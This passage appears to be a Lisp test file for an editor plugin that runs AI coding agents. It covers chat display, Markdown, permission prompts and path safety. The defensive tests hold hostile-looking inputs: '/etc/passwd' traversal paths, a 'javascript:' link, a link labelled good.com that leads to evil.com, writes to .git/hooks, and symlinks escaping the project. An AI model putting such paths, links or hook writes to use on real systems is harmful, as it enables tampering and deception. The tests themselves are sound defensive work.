(uiop:define-package :lem-acp/tests/chat-test
  (:use :cl :rove :lem-acp :lem-acp/client)
  (:import-from :lem-acp/tests/client-test
                :*fake-agent*)
  ;; Shared with other test files, such as review-test.lisp.
  (:export
   :call-with-session
   :with-session
   :run-events
   :state-p
   :asked-p
   :answer-with
   :text
   :shows-p
   :say
   :write-file))
(in-package :lem-acp/tests/chat-test)

;;; Helpers. The tests play the part of the editor: they run the events that the
;;; agent's thread puts in the queue.

(defun run-events (done-p &optional (seconds 10))
  (loop :with end := (+ (get-internal-real-time)
                        (* seconds internal-time-units-per-second))
        :until (funcall done-p)
        :do (assert (< (get-internal-real-time) end) () "Nothing happened in ~D seconds" seconds)
            (lem:receive-event 0.02)))

(defun state-p (session state)
  (lambda () (eq state (lem-acp::session-state session))))

(defun asked-p (session)
  (lambda () (lem-acp::session-questions session)))

(defun answer-with (session label)
  (let ((question (first (lem-acp::session-questions session))))
    (lem-acp::answer session question
                     (find label (lem-acp::question-options question)
                           :key #'lem-acp::option-label :test #'string=))))

(defun text (session)
  (lem:buffer-text (lem-acp::session-buffer session)))

(defun shows-p (session string)
  (search string (text session)))

(defun say (session text)
  (lem-acp::send-prompt session text)
  (run-events (lambda () (not (funcall (state-p session :working))))))

(defun call-with-session (function &optional (start #'lem-acp::start-new))
  (lem-fake-interface:with-fake-interface ()
    (lem/common/timer:with-timer-manager (make-instance 'lem-core::lem-timer-manager)
      (uiop:with-temporary-file (:pathname marker)
        (let* ((directory (uiop:ensure-directory-pathname
                           ;; A name of its own: two runs at once get the same temporary names,
                           ;; and the tests also use folders next to this one.
                           (format nil "~A-~36R-project" (uiop:native-namestring marker)
                                   (random (expt 36 8) (make-random-state t)))))
               (session nil))
          (ensure-directories-exist directory)
          (unwind-protect
               (progn
                 (setf session (lem-acp::open-session "fake" *fake-agent*
                                                      (uiop:native-namestring directory)
                                                      start))
                 (when (eq start #'lem-acp::start-new)
                   (run-events (state-p session :ready)))
                 (funcall function session (uiop:native-namestring (truename directory))))
            (when session
              (lem-acp::close-session session)
              (lem:delete-buffer (lem-acp::session-buffer session)))
            ;; A write can open a file's own buffer (to show it as hunks): close it
            ;; too, or its pending hunks would leak into the next test's buffer list.
            (dolist (buffer (lem:buffer-list))
              (let ((filename (lem:buffer-filename buffer)))
                (when (and filename
                          (lem-acp::inside-p (lem-acp::real-path (uiop:native-namestring filename))
                                              (uiop:native-namestring (truename directory))))
                  (lem:delete-buffer buffer))))
            (uiop:delete-directory-tree directory :validate t)))))))

(defmacro with-session ((session &optional (directory (gensym))) &body body)
  `(call-with-session (lambda (,session ,directory)
                        (declare (ignorable ,directory))
                        ,@body)))

(defun write-file (path text)
  (ensure-directories-exist path)
  (with-open-file (out path :direction :output :if-exists :supersede)
    (write-string text out)))

;;; Helpers that feed SESSION/UPDATE directly, with no agent, and check colours.

(defun with-bare-session (function)
  "A session with no agent, for feeding notifications straight to ON-NOTIFICATION."
  (lem-fake-interface:with-fake-interface ()
    (lem/common/timer:with-timer-manager (make-instance 'lem-core::lem-timer-manager)
      (let* ((buffer (lem:make-buffer (lem:unique-buffer-name "*fuzz*") :enable-undo-p nil))
             (session (make-instance 'lem-acp::session :name "fuzz" :directory "/tmp/"
                                     :buffer buffer :start (constantly nil))))
        (lem-acp::set-up-buffer session)
        (unwind-protect (funcall function session)
          (lem:delete-buffer buffer))))))

(defun feed-chunks (session chunks)
  (dolist (chunk chunks)
    (lem-acp::on-notification
     session "session/update"
     (object "update" (object "sessionUpdate" "agent_message_chunk"
                              "content" (object "type" "text" "text" chunk))))))

(defun split-at (text size)
  "TEXT as a list of chunks of SIZE characters; the last one may be shorter."
  (loop :with i := 0
        :while (< i (length text))
        :collect (subseq text i (min (length text) (+ i size)))
        :do (incf i size)))

(defun fed-text (input size render)
  "INPUT fed in chunks of SIZE characters through a fresh, bare session."
  (with-bare-session
   (lambda (session)
     (let ((lem-acp:*render-markdown* render))
       (feed-chunks session (split-at input size))
       (lem-acp::finish-markdown-stream session)
       (text session)))))

(defun attribute-at (session position)
  "The attribute at POSITION (a character offset from the start of the buffer)."
  (let ((point (lem:copy-point (lem:buffer-start-point (lem-acp::session-buffer session))
                               :temporary)))
    (lem:character-offset point position)
    (lem:ensure-attribute (lem:text-property-at point :attribute) nil)))

;;; Tests

(deftest does-not-change-lem
  (testing "no function that the package defines belongs to Lem"
    (ok (null (loop :for symbol :being :the :external-symbols :of :lem
                    :when (and (fboundp symbol)
                               (let ((file (ignore-errors
                                            (namestring
                                             (sb-introspect:definition-source-pathname
                                              (sb-introspect:find-definition-source
                                               (fdefinition symbol)))))))
                                 (and file (search "/lem-acp/src/" file))))
                      :collect symbol)))))

(deftest line-diffs
  (flet ((kinds (old new) (mapcar #'car (lem-acp::diff old new))))
    (ok (equal (kinds '("a" "b" "c") '("a" "x" "c")) '(:same :removed :added :same)))
    (ok (equal (kinds '() '("a")) '(:added)))
    (ok (equal (kinds '("a") '()) '(:removed)))
    (ok (equal (kinds '("a") '("a")) '(:same)))
    (ok (equal (kinds '("a" "a") '("a")) '(:same :removed)))
    (ok (equal (kinds '("a") '("a" "a")) '(:same :added))))
  (testing "applying a diff gives the new text"
    (let ((state (sb-ext:seed-random-state 1)))
      (flet ((some-lines ()
               (loop :repeat (random 12 state)
                     :collect (string (char "abc" (random 3 state))))))
        (ok (loop :repeat 500
                  :always (let* ((old (some-lines)) (new (some-lines))
                                 (diff (lem-acp::diff old new)))
                            (and (equal old (mapcar #'cdr (remove :added diff :key #'car)))
                                 (equal new (mapcar #'cdr (remove :removed diff :key #'car)))))))))))

(deftest paths
  (ok (null (lem-acp::real-path "relative.txt")))
  (ok (null (lem-acp::real-path "/tmp/../etc/passwd")))
  (ok (null (lem-acp::real-path "")))
  (ok (equal (lem-acp::real-path "/") "/"))
  (ok (lem-acp::inside-p "/a/b/c" "/a/b"))
  (ok (not (lem-acp::inside-p "/a/bc" "/a/b")))
  (ok (lem-acp::protected-p "/a/.git/config"))
  (ok (not (lem-acp::protected-p "/a/.gitignore"))))

(deftest slices
  (let ((text (format nil "1~%2~%3")))
    (ok (equal (lem-acp::slice-lines text nil nil) text))
    (ok (equal (lem-acp::slice-lines text 2 1) (format nil "2~%")))
    (ok (equal (lem-acp::slice-lines text 2 nil) (format nil "2~%3")))
    (ok (equal (lem-acp::slice-lines text 9 5) ""))
    (ok (equal (lem-acp::slice-lines text 1 0) ""))))

(deftest conversation
  (with-session (session)
    (testing "what the user is typing stays while the agent speaks"
      (lem-acp::set-input session "half a mess")
      (say session "hello")
      (ok (shows-p session "> hello"))
      (ok (shows-p session "Hello there"))
      (ok (equal (lem-acp::input-string session) "half a mess")))
    (testing "text outside ASCII"
      (say session "unicode")
      (ok (shows-p session "niño 日本 🎉")))
    (testing "a tool call folds to its one line once it is finished"
      (say session "tool")
      (let ((edit (shows-p session "[done] Edit a.txt"))
            (after (shows-p session "after the tool")))
        (ok (and edit after (< edit after)))
        (ok (not (shows-p session "[pending]")))
        (ok (not (shows-p session "+ TWO"))))
      (testing "and a key opens it again"
        (let ((point (lem:copy-point (lem:buffer-start-point (lem-acp::session-buffer session))
                                     :temporary)))
          (lem:character-offset point (shows-p session "[done] Edit a.txt"))
          (lem-acp::toggle-tool-at-point point))
        (ok (shows-p session "+ TWO"))))
    (testing "a plan is updated in its place"
      (say session "plan")
      (ok (shows-p session "[x] look"))
      (ok (shows-p session "[~] fix"))
      (ok (not (shows-p session "[~] look")))
      (ok (< (shows-p session "[x] look") (shows-p session "working on it"))))
    (testing "an error answer leaves the conversation open"
      (say session "fail")
      (ok (shows-p session "It broke"))
      (say session "hello")
      (ok (funcall (state-p session :ready))))
    (testing "extra context is sent, and shown as a reference"
      (lem-acp::send-prompt session "look"
                            (list (object "type" "resource"
                                          "resource" (object "uri" "file:///x.py#L1-L2"
                                                             "text" "secret of the file"))))
      (run-events (state-p session :ready))
      (ok (shows-p session "[file:///x.py#L1-L2]"))
      (ok (not (shows-p session "secret of the file"))))
    (testing "messages from the future are ignored"
      (say session "unknown")
      (ok (shows-p session "not found")))
    (testing "what was said cannot be edited"
      (ok (signals (lem:insert-string
                    (lem:buffer-start-point (lem-acp::session-buffer session)) "x")
                   'lem:read-only-error)))))

(deftest markdown
  (with-session (session)
    (say session "markdown")
    (ok (shows-p session "# Heading"))
    (ok (shows-p session "**bold**"))
    (ok (shows-p session "*em*"))
    (ok (shows-p session "`code`"))
    (ok (shows-p session "> a quote"))
    (testing "a link keeps its text and its address, as one button"
      (ok (shows-p session "[link](https://example.com/x)")))
    (testing "a list keeps the marker the agent sent"
      (ok (shows-p session "- one"))
      (ok (not (shows-p session (format nil "~A one" (code-char #x2022))))))
    (testing "a table is aligned with its pipes"
      (ok (shows-p session "| A"))
      (ok (shows-p session "| 1")))
    (testing "a code block keeps its text"
      (ok (shows-p session "def f():"))
      (ok (shows-p session "return 1")))
    (ok (shows-p session "done."))
    (testing "three characters at a time does not confuse any of it"
      (ok (< (shows-p session "# Heading") (shows-p session "**bold**")
             (shows-p session "done."))))
    (testing "a code span can hold a line break"
      (say session "multiline-code")
      (ok (shows-p session (format nil "`co~%de`")))))
  (testing "a variable turns it off"
    (let ((lem-acp:*render-markdown* nil))
      (with-session (session)
        (say session "markdown")
        (ok (shows-p session "# Heading"))
        (ok (shows-p session "- one"))
        (ok (not (shows-p session (format nil "~A one" (code-char #x2022)))))))))

(deftest a-long-answer
  ;; A generous timeout, not the default: thousands of lines over a real agent
  ;; process is slower on a busy machine, even though it is still well under a
  ;; second in a quiet one.
  (with-session (session)
    (lem-acp::send-prompt session "flood")
    (run-events (lambda () (not (funcall (state-p session :working)))) 60)
    (ok (shows-p session "line 0 of plain text"))
    (ok (shows-p session "line 4999 of plain text")))
  (with-session (session)
    (lem-acp::send-prompt session "code-flood")
    (run-events (lambda () (not (funcall (state-p session :working)))) 60)
    (ok (shows-p session "x0 = 0"))
    (ok (shows-p session "x2999 = 2999"))))

(deftest tool-folding
  (with-session (session)
    (say session "tool")
    (testing "one key opens or closes every tool call"
      (lem-acp::toggle-all-tools session)
      (ok (shows-p session "+ TWO"))
      (ok (shows-p session "[show less]"))
      (lem-acp::toggle-all-tools session)
      (ok (not (shows-p session "+ TWO"))))))

;;; Drawing Markdown, links and the working indicator

(defparameter *awkward-inputs*
  (list "plain text, nothing special"
        "**bold** and *em* and `code` together"
        (format nil "# Heading~%more text")
        (format nil "> a quote~%more text")
        (format nil "- one~%+ two~%* three")
        (format nil "1. one~%2. two")
        (format nil "```python~%def f():~%    pass~%```~%after")
        "a \\* literal star, a \\\\ backslash, and \\q not an escape"
        "a trailing backslash at the very end\\"
        (format nil "line one~C~%line two~C~%" #\Return #\Return)
        (format nil "```~C~%code~C~%```~C~%after" #\Return #\Return #\Return)
        "a [link](http://example.com/a_(b)) in a sentence"
        (format nil "one `lone backtick~%~%next paragraph~%# Heading~%")
        (format nil "node_modules and under_score_word together~%more text~%")
        "callbacks[i](event) in a sentence"
        "42"))

(deftest no-text-is-lost-reordered-or-repeated
  ;; The same input, split small and split whole, drawn and plain, must give the
  ;; same text, apart from where a change is the point of it.
  (dolist (input *awkward-inputs*)
    (let ((off (fed-text input 1000 nil)))
      (dolist (size '(1 2 3 5 1000))
        (testing (format nil "~S at ~D characters" input size)
          (ok (equal (fed-text input size t) off)))))))

(deftest held-text-before-something-else
  ;; FINISH-MARKDOWN-STREAM must run before a tool call, a question, the next
  ;; prompt, or an old conversation's note, not only before another message.
  (with-session (session)
    (testing "before a permission question"
      (lem-acp::send-prompt session "table-then-ask")
      (run-events (asked-p session))
      (ok (shows-p session "| 1 | 2 |"))
      (answer-with session "Allow once")
      (run-events (state-p session :ready))))
  (with-session (session)
    (testing "before a tool call"
      (say session "table-then-tool")
      (ok (shows-p session "| 1 | 2 |"))
      (ok (shows-p session "[done] Run it"))
      (ok (< (shows-p session "| 1 | 2 |") (shows-p session "[done] Run it")))))
  (with-session (session)
    (testing "before the next prompt, after a turn abandoned with the second C-c C-c"
      (lem-acp::send-prompt session "held-then-hang")
      (run-events (lambda () (shows-p session "see")))
      (lem-acp::cancel-turn session)
      (lem-acp::cancel-turn session)
      (say session "next question")
      (ok (shows-p session "[the docs"))
      (ok (not (shows-p session "question[the docs")))))
  (call-with-session
   (lambda (session project)
     (declare (ignore project))
     (testing "in an old conversation that continues"
       (run-events (asked-p session))
       (answer-with session (lem-acp::option-label
                             (second (lem-acp::question-options
                                     (first (lem-acp::session-questions session))))))
       (run-events (state-p session :ready))
       (ok (shows-p session "It was."))
       (ok (shows-p session "[here"))
       (ok (< (shows-p session "It was.") (shows-p session "[here")
              (shows-p session "The conversation continues here.")))))
   #'lem-acp::start-old))

(deftest code-blocks-are-coloured
  ;; ENABLE-SYNTAX-HIGHLIGHT must be true during the scan, and the point taken
  ;; for the whole block must come after flushing prose from the same chunk.
  (with-bare-session
   (lambda (session)
     (feed-chunks session (list (format nil "**bold** text~%```python~%x = 1~%```~%")))
     (lem-acp::finish-markdown-stream session)
     (testing "the code has some attribute, not the plain uncoloured one"
       (ok (not (eql (attribute-at session (search "x = 1" (text session)))
                     (lem:ensure-attribute 'lem-acp::code-span-attribute)))))
     (testing "the bold prose before it, in the same chunk, keeps its own attribute"
       (ok (eql (attribute-at session (search "bold" (text session)))
               (lem:ensure-attribute 'lem-acp::strong-attribute)))))))

(deftest a-markdown-code-block-ends
  ;; Lem's Markdown mode scans the code blocks inside its own text again; on a block
  ;; that is itself Markdown that scan never returned, and the editor stopped.
  (testing "no colours are asked from the Markdown mode"
    (ok (null (lem-acp::code-syntax-table "markdown")))
    (ok (null (lem-acp::code-syntax-table "Markdown"))))
  (with-bare-session
   (lambda (session)
     (testing "the block is drawn, and what follows it too"
       (ok (handler-case
               (sb-ext:with-timeout 20
                 (feed-chunks session
                              (list (format nil "before~%```markdown~%# Title~%~%```python~%x = 1~%```~%~%text~%```~%after~%")))
                 (lem-acp::finish-markdown-stream session)
                 t)
             (sb-ext:timeout () nil)))
       (ok (search "# Title" (text session)))
       (ok (search "after" (text session)))))))

(deftest stray-marks-do-not-spoil-the-rest
  ;; A mark that never closes must not change how what follows is drawn.
  (with-bare-session
   (lambda (session)
     (feed-chunks session (list (format nil "one `lone backtick~%~%# Heading~%")))
     (lem-acp::finish-markdown-stream session)
     (testing "a lone backtick ends its code span at the blank line"
       (ok (eql (attribute-at session (search "Heading" (text session)))
               (lem:ensure-attribute 'lem-acp::title-attribute))))))
  (with-bare-session
   (lambda (session)
     (feed-chunks session (list (format nil "node_modules is big~%more text~%# Heading~%")))
     (lem-acp::finish-markdown-stream session)
     (testing "\"_\" between two letters or digits is not a mark"
       (ok (eql (attribute-at session (search "Heading" (text session)))
               (lem:ensure-attribute 'lem-acp::title-attribute))))))
  (with-bare-session
   (lambda (session)
     (feed-chunks session (list (format nil "# **Heading**~%```python~%x = 1~%```~%")))
     (lem-acp::finish-markdown-stream session)
     (testing "a fence right after a heading does not carry over its bold"
       (ok (not (eql (attribute-at session (search "x = 1" (text session)))
                     (lem:ensure-attribute 'lem-acp::strong-attribute))))))))

(deftest tables-and-lists
  ;; Table cells with pipes, and list markers.
  (testing "an escaped pipe and a backtick-protected one are not extra columns"
    (ok (equal (lem-acp::split-row "x || y") '("x" "" "y")))
    (ok (equal (lem-acp::split-row "c \\| d | e") '("c | d" "e")))
    (ok (equal (lem-acp::split-row "a `b|c` d | e") '("a `b|c` d" "e"))))
  (with-bare-session
   (lambda (session)
     (feed-chunks session (list (format nil "| A | B |~%|---|---|~%| 1 | 2 |~%Done.~%")))
     (lem-acp::finish-markdown-stream session)
     (testing "the separator row is shown, so a copy is still Markdown"
       (ok (search "|---|---|" (text session))))
     (testing "the line after the table does not run into its last row"
       (ok (not (search "2 |Done." (text session)))))))
  (with-bare-session
   (lambda (session)
     (feed-chunks session (list (format nil "+ added~%- removed~%")))
     (lem-acp::finish-markdown-stream session)
     (testing "+ and - keep their own meaning"
       (ok (search "+ added" (text session)))
       (ok (search "- removed" (text session)))))))

(deftest links
  ;; What a link can open, and what it asks first.
  (testing "only http and https are ever opened"
    (ok (lem-acp::web-address-p "http://x"))
    (ok (lem-acp::web-address-p "HTTPS://x"))
    (ok (not (lem-acp::web-address-p "file:///etc/passwd")))
    (ok (not (lem-acp::web-address-p "javascript:alert(1)")))
    (ok (not (lem-acp::web-address-p "./evil.desktop"))))
  (testing "the address reaches the program whole, not through NAMESTRING"
    (ok (equal (lem-acp::open-command "https://example.com/x") '("xdg-open" "https://example.com/x"))))
  (with-bare-session
   (lambda (session)
     (feed-chunks session (list "[https://good.com](https://evil.com)"))
     (lem-acp::finish-markdown-stream session)
     (testing "the real target is in the buffer, not just the label"
       (ok (search "https://evil.com" (text session))))
     (testing "pressing it asks, and the question shows the real target"
       (let ((button (lem/button:button-at (lem:buffer-start-point (lem-acp::session-buffer session)))))
         (ok button)
         (lem/button:button-action button)
         (ok (lem-acp::session-questions session))
         (ok (search "https://evil.com"
                     (lem-acp::question-text (first (lem-acp::session-questions session)))))
         (lem-acp::answer session (first (lem-acp::session-questions session)) nil)))))
  (with-bare-session
   (lambda (session)
     (feed-chunks session (list "[docs](./readme.md)"))
     (lem-acp::finish-markdown-stream session)
     (testing "a relative path is only shown, never asked about or opened"
       (let ((button (lem/button:button-at (lem:buffer-start-point (lem-acp::session-buffer session)))))
         (lem/button:button-action button)
         (ok (not (lem-acp::session-questions session))))))))

(deftest a-line-with-many-marks
  ;; The marks drawn on one line are capped, so this must not take anywhere near
  ;; as long as it would uncapped (tens of seconds for a line this size).
  (let ((input (with-output-to-string (out)
                 (dotimes (i 3000) (write-string "**bo** `co` x " out)))))
    (with-bare-session
     (lambda (session)
       (let ((start (get-internal-real-time)))
         (feed-chunks session (list input))
         (lem-acp::finish-markdown-stream session)
         (ok (< (/ (- (get-internal-real-time) start) (float internal-time-units-per-second))
                5.0)))))))

(deftest working-indicator-timing
  ;; The one timer that every conversation shares runs once a turn has begun,
  ;; and a tick after the turn is cancelled leaves none. A second turn counts its
  ;; seconds from zero. No real SLEEP: the elapsed time is faked by moving
  ;; SESSION-TURN-TIME back, which is deterministic and leaves no wait running.
  ;; The global element is off: nothing but the chat's own window counts here.
  (let ((lem-acp:*global-status* nil))
    (with-session (session)
      (testing "the shared timer stops once nothing is working"
        (lem-acp::send-prompt session "slow")
        (run-events (lambda () (search "working" (lem-acp::status-text session))))
        (ok lem-acp::*working-timer*)
        (lem-acp::cancel-turn session)
        (run-events (state-p session :ready))
        (lem-acp::tick-working-animation)
        (ok (not lem-acp::*working-timer*)))))
  (with-session (session)
    ;; A turn that ends on its own (answering a question), not by cancelling it,
    ;; so a queued message is sent by SEND-WAITING, the ordinary path, not given
    ;; back to the user as CANCEL-TURN would do.
    (testing "the seconds start fresh on a second turn begun right after the first"
      (lem-acp::send-prompt session "permission")
      (decf (lem-acp::session-turn-time session) 5)
      (run-events (asked-p session))
      (lem-acp::send-prompt session "slow") ; queued: turn 1 is not over yet
      (answer-with session "Allow once") ; turn 1 ends on its own: the queue is sent, not returned
      (run-events (lambda () (= 2 (lem-acp::session-turn session))))
      (ok (not (search "0:05" (lem-acp::status-text session))))
      (lem-acp::cancel-turn session)
      (run-events (state-p session :ready)))))

(deftest a-failed-call-is-not-folded
  ;; A failed call shows its reason without being opened. "[show less]" is
  ;; covered in TOOL-FOLDING above, once the tool is open.
  (with-session (session)
    (say session "broken-tool")
    (ok (shows-p session "permission denied"))
    (ok (shows-p session "[failed] Edit a.txt"))))

(deftest permissions
  (with-session (session)
    (lem-acp::send-prompt session "permission")
    (run-events (asked-p session))
    (ok (shows-p session "$ ls -la /tmp"))
    (answer-with session "Allow once")
    (run-events (state-p session :ready))
    (ok (shows-p session "you chose yes"))
    (testing "stopping the turn cancels the question"
      (lem-acp::send-prompt session "permission")
      (run-events (asked-p session))
      (lem-acp::cancel-turn session)
      (run-events (state-p session :ready))
      (ok (shows-p session "-> Cancelled"))
      (ok (shows-p session "Stopped.")))))

(deftest files
  (with-session (session project)
    (let ((file (format nil "~Aa.txt" project)))
      (write-file file (format nil "on disk~%"))
      (testing "inside the project there is no question"
        (say session (format nil "read ~A" file))
        (ok (shows-p session "on disk")))
      (testing "the agent sees changes that are not saved"
        (let ((buffer (lem:find-file-buffer file)))
          (lem:insert-string (lem:buffer-start-point buffer) "unsaved ")
          (say session (format nil "read ~A" file))
          (ok (shows-p session "unsaved on disk"))
          (testing "and writing changes the open buffer too, as a hunk to decide"
            (say session (format nil "write ~A" file))
            (ok (lem-acp::buffer-hunks buffer))
            (ok (equal (lem:buffer-text buffer) (format nil "new text~%")))
            (ok (equal (uiop:read-file-string file) (format nil "new text~%")))
            (ok (not (lem:buffer-modified-p buffer))))
          (lem:delete-buffer buffer)))
      (testing "a new file in a new directory"
        (say session (format nil "write ~Anew/b.txt" project))
        (ok (uiop:file-exists-p (format nil "~Anew/b.txt" project))))
      (testing "a protected file asks, and rejecting leaves it alone"
        (lem-acp::send-prompt session (format nil "write ~A.git/hooks/x" project))
        (run-events (asked-p session))
        (answer-with session "Reject")
        (run-events (state-p session :ready))
        (ok (not (uiop:file-exists-p (format nil "~A.git/hooks/x" project)))))
      (testing "a link that leaves the project asks"
        (uiop:run-program (list "ln" "-s" "/etc" (format nil "~Alink" project)))
        (lem-acp::send-prompt session (format nil "read ~Alink/hostname" project))
        (run-events (asked-p session))
        (answer-with session "Reject")
        (run-events (state-p session :ready))
        (ok (shows-p session "refused"))
        (uiop:delete-file-if-exists (format nil "~Alink" project))))))

(deftest allowing-a-whole-directory
  (with-session (session project)
    (let* ((outside (format nil "~A-outside/" (string-right-trim "/" project)))
           (secret (format nil "~A.git/config" outside)))
      (unwind-protect
           (progn
             (write-file (format nil "~Aone.txt" outside) "first")
             (write-file (format nil "~Atwo.txt" outside) "second")
             (lem-acp::send-prompt session (format nil "read ~Aone.txt" outside))
             (run-events (asked-p session))
             (answer-with session (format nil "Allow to read all of ~A"
                                          (string-right-trim "/" outside)))
             (run-events (state-p session :ready))
             (ok (shows-p session "first"))
             (testing "the next file there does not ask"
               (say session (format nil "read ~Atwo.txt" outside))
               (ok (shows-p session "second")))
             (testing "writing there is another permission"
               (lem-acp::send-prompt session (format nil "write ~Atwo.txt" outside))
               (run-events (asked-p session))
               (answer-with session "Reject")
               (run-events (state-p session :ready))
               (ok (equal "second" (uiop:read-file-string (format nil "~Atwo.txt" outside)))))
             (testing "a protected file there still asks"
               (lem-acp::send-prompt session (format nil "write ~A" secret))
               (run-events (asked-p session))
               (answer-with session "Reject")
               (run-events (state-p session :ready))
               (ok (not (uiop:file-exists-p secret)))))
        (uiop:delete-directory-tree (uiop:ensure-directory-pathname outside)
                                    :validate t)))))

(deftest an-agent-that-dies
  (with-session (session)
    (say session "die")
    (run-events (state-p session :closed))
    (ok (shows-p session "exited with code 3"))
    (ok (shows-p session "out of coffee"))))

(deftest settings
  (with-session (session)
    (ok (search " ready · Ask · Small " (lem-acp::status-text session)))
    (lem-acp::change-option session "model" "m2")
    (run-events (lambda () (search "Large" (lem-acp::status-text session))))
    (testing "an agent with modes only among its settings"
      (setf (lem-acp::session-modes session) '()
            (lem-acp::session-options session)
            (list (object "id" "m" "name" "Mode" "category" "mode" "currentValue" "p"
                          "options" (list (object "value" "p" "name" "Plan")))))
      ;; STATUS-TEXT reads the cached :MODE fact, not these slots directly:
      ;; a direct setf (as above) needs telling, the way a real update would.
      (lem-acp::note-options session)
      (ok (search " ready · Plan " (lem-acp::status-text session))))
    (say session "usage")
    (ok (search "50/200 25%" (lem-acp::status-text session))))
  (testing "settings for new conversations"
    (let ((lem-acp:*options* '(("fake" ("model" . "m2")))))
      (with-session (session)
        (run-events (lambda () (search "Large" (lem-acp::status-text session))))
        (ok t)))))

(deftest working-indicator
  (with-session (session)
    (lem-acp::send-prompt session "slow")
    (run-events (lambda () (search "working" (lem-acp::status-text session))))
    (ok (search "working" (lem-acp::status-text session)))
    (lem-acp::cancel-turn session)
    (run-events (state-p session :ready))
    (ok (search "ready" (lem-acp::status-text session)))))

(deftest names-in-the-modeline
  (ok (equal (lem-acp::short-name "Provider / Model 5 (fast, new)") "Model 5"))
  (ok (equal (lem-acp::short-name nil) ""))
  (ok (= 24 (length (lem-acp::short-name (make-string 80 :initial-element #\x))))))

(deftest completing-letter-by-letter
  (let ((choices (list "nimbus" "claude" "gemini" "goose" "kimi" "opencode")))
    (dolist (input '("" "o" "op" "ope"))
      (ok (member "opencode" (lem-acp::complete-choice input choices) :test #'equal))))
  (ok (equal '("Model" "Session Mode")
             (lem-acp::complete-choice "mod" '("Effort" "Session Mode" "Model")))))

(deftest choosing
  (let ((choices '("Build" "Plan" "Model 1" "Model 10")))
    (flet ((match (input) (lem-acp::match-choice input choices)))
      (ok (equal (match "build") "Build"))
      (ok (equal (match "pla") "Plan"))
      (ok (equal (match "Model 1") "Model 1"))
      (ok (null (match "model")))
      (ok (null (match "")))
      (ok (null (match "other"))))))

(deftest dates
  (ok (null (lem-acp::local-date nil)))
  (ok (null (lem-acp::local-date "yesterday")))
  (ok (equal (lem-acp::local-date "2026-02-01T10:05:00") "2026-02-01 10:05"))
  (ok (= 16 (length (lem-acp::local-date "2026-02-01T10:05:00.123Z")))))

(deftest messages-that-wait
  (with-session (session)
    (lem-acp::send-prompt session "slow")
    (lem-acp::send-prompt session "first")
    (lem-acp::send-prompt session "second")
    (ok (search "2 waiting" (lem-acp::status-text session)))
    (testing "stopping gives them back, before what is being typed"
      (lem-acp::set-input session "third")
      (lem-acp::cancel-turn session)
      (run-events (state-p session :ready))
      (ok (equal (lem-acp::input-string session) (format nil "first~%second~%third")))
      (ok (not (shows-p session "echo: first"))))
    (testing "they are sent in order when the agent is free"
      (lem-acp::set-input session "")
      (lem-acp::send-prompt session "permission")
      (lem-acp::send-prompt session "one")
      (lem-acp::send-prompt session "two")
      (run-events (asked-p session))
      (answer-with session "Allow once")
      (run-events (lambda () (shows-p session "echo: two")))
      (ok (< (shows-p session "you chose yes") (shows-p session "echo: one")
             (shows-p session "echo: two"))))))

(deftest an-agent-that-does-not-stop
  (with-session (session)
    (lem-acp::send-prompt session "stubborn")
    (run-events (lambda () (shows-p session "not listening")))
    (lem-acp::cancel-turn session)
    (ok (search "stopping" (lem-acp::status-text session)))
    (lem-acp::cancel-turn session)
    (ok (funcall (state-p session :ready)))
    (testing "it cannot ask or write any more"
      (ask-about session 1 "ls")
      (ok (null (lem-acp::session-questions session))))
    (testing "its late answer does not end the next turn"
      (say session "hello")
      (ok (shows-p session "Hello there")))))

(deftest details-that-come-later
  (with-session (session)
    (lem-acp::send-prompt session "later")
    (run-events (lambda () (shows-p session "$ rm -r build")))
    (answer-with session "Allow once")
    (run-events (state-p session :ready))
    (ok (shows-p session "-> Allow once"))))

(deftest odd-agents
  (with-session (session project)
    (say session "child")
    (ok (shows-p session "from the parent"))
    (ok (not (shows-p session "from the child")))
    (say session "weird")
    (ok (shows-p session "survived"))
    (say session (format nil "missing ~Anew.txt" project))
    (ok (shows-p session "no such file"))))

(deftest old-conversations
  (flet ((label (session n)
           (lem-acp::option-label
            (nth n (lem-acp::question-options
                    (first (lem-acp::session-questions session)))))))
    (testing "the user chooses, and reads it again"
      (call-with-session
       (lambda (session project)
         (declare (ignore project))
         (run-events (asked-p session))
         (ok (search "  Newest" (label session 0)))
         (ok (search "  Fix the cart" (label session 1)))
         (ok (null (nthcdr 2 (lem-acp::question-options
                              (first (lem-acp::session-questions session))))))
         (answer-with session (label session 1))
         (run-events (state-p session :ready))
         (ok (shows-p session "> is it broken?"))
         (ok (shows-p session "It was."))
         (ok (equal (lem-acp::session-id session) "old"))
         (ok (search "Large" (lem-acp::status-text session))))
       #'lem-acp::start-old))
    (testing "one that cannot be opened leaves a new one"
      (call-with-session
       (lambda (session project)
         (declare (ignore project))
         (run-events (asked-p session))
         (answer-with session (label session 0))
         (run-events (state-p session :ready))
         (ok (shows-p session "Too old"))
         (say session "hello")
         (ok (shows-p session "Hello there")))
       #'lem-acp::start-old))))

;;; What an agent or a project could do to the user

(defun link (target path)
  (uiop:run-program (list "ln" "-s" target path)))

(deftest links-that-lead-out
  (with-session (session project)
    (let ((outside (format nil "~A-outside" (string-right-trim "/" project))))
      (link outside (format nil "~Anowhere" project))
      (link (format nil "~Anowhere" project) (format nil "~Achain" project))
      (link ".git/hooks/pre-commit" (format nil "~Ahook" project))
      (link "loop" (format nil "~Aloop" project))
      (testing "also when their target does not exist"
        (ok (equal outside (lem-acp::real-path (format nil "~Achain" project))))
        (dolist (name '("nowhere" "chain" "hook"))
          (lem-acp::send-prompt session (format nil "write ~A~A" project name))
          (run-events (asked-p session))
          (answer-with session "Reject")
          (run-events (state-p session :ready)))
        (ok (not (probe-file outside))))
      (testing "one with a target that cannot be read"
        (uiop:run-program (list "sh" "-c" "ln -s \"$(printf 'd\\377/../../x')\" \"$1\"" "sh"
                                (format nil "~Aodd" project)))
        (ok (null (lem-acp::real-path (format nil "~Aodd" project)))))
      (testing "one that goes around is refused"
        (ok (null (lem-acp::real-path (format nil "~Aloop" project)))))
      (testing "a protected folder with another name"
        (ensure-directories-exist (format nil "~Acfg/" project))
        (link "cfg" (format nil "~A.claude" project))
        (ok (lem-acp::protected-p (format nil "~A.claude/settings.json" project))))
      (testing "one that changes while the user reads the question"
        (lem-acp::send-prompt session (format nil "write ~Anowhere" project))
        (run-events (asked-p session))
        (uiop:delete-file-if-exists (format nil "~Anowhere" project))
        (link (format nil "~A2" outside) (format nil "~Anowhere" project))
        (answer-with session "Allow once")
        (run-events (state-p session :ready))
        (ok (not (probe-file outside)))
        (ok (not (probe-file (format nil "~A2" outside)))))
      ;; So that deleting the project does not follow them.
